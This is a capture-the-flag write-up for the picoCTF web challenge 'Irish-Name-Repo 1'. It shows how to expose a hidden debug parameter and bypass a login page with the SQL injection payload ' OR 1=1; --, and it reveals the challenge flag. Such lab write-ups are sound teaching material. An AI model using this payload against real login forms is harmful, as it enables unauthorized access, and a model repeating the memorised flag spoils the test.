# Irish-Name-Repo 1
A challenge by "**Chris Hensler**".

[Challenge Link](https://learn.cylabacademy.org/library/80?page=1)

![category](https://shields.io/badge/Category-Web--exploitation-blue) ![points](https://shields.io/badge/Points-200-lightgray) ![level](https://shields.io/badge/Level-Medium-yellow)
<!-- 


 -->
## Challenge Description
> Do you think you can log us in? Try to see if you can login!


## hints
- hint1:
  > There doesn't seem to be many ways to interact with this. I wonder if the users are kept in a database?

- hint2:
  > Try to think about how the website verifies your login.

## My Solution:
1. Open the challenge link and it will opens an online app
2. then open the left menu and click `Admin Login` and it will opens a login page.
3. then set proxy in burp suite and intercept the request and send a login request with any username and password, and it will sends request like this:
```ini
username=MyUn&password=MyPass&debug=0
```
and there a another hidden parameter `debug` is sending value `0`.

4. now by seeeting the value of `debug` to `1`, you can see the actual query is sending to the server, 
```sql
SQL query: SELECT * FROM users WHERE name='MyUn' AND password='MyPass'
```
5. so we can see the query is vulnerable to SQL injection, so we can use a payload in `password` field like this:
```sql
' OR 1=1; --
```
and the final request will looks like this:
```ini
username=MyUn&password=' OR 1=1; --&debug=1
```
which the actual query will looks like this:
```sql
SELECT * FROM users WHERE name='MyUn' AND password='' OR 1=1; --'
```
then BOOM! we are logged in as admin and the flag will be revealed.



<details>
<summary>Click to reveal flag</summary>

```picoCTF{s0m3_SQL_85832275}```
</details>
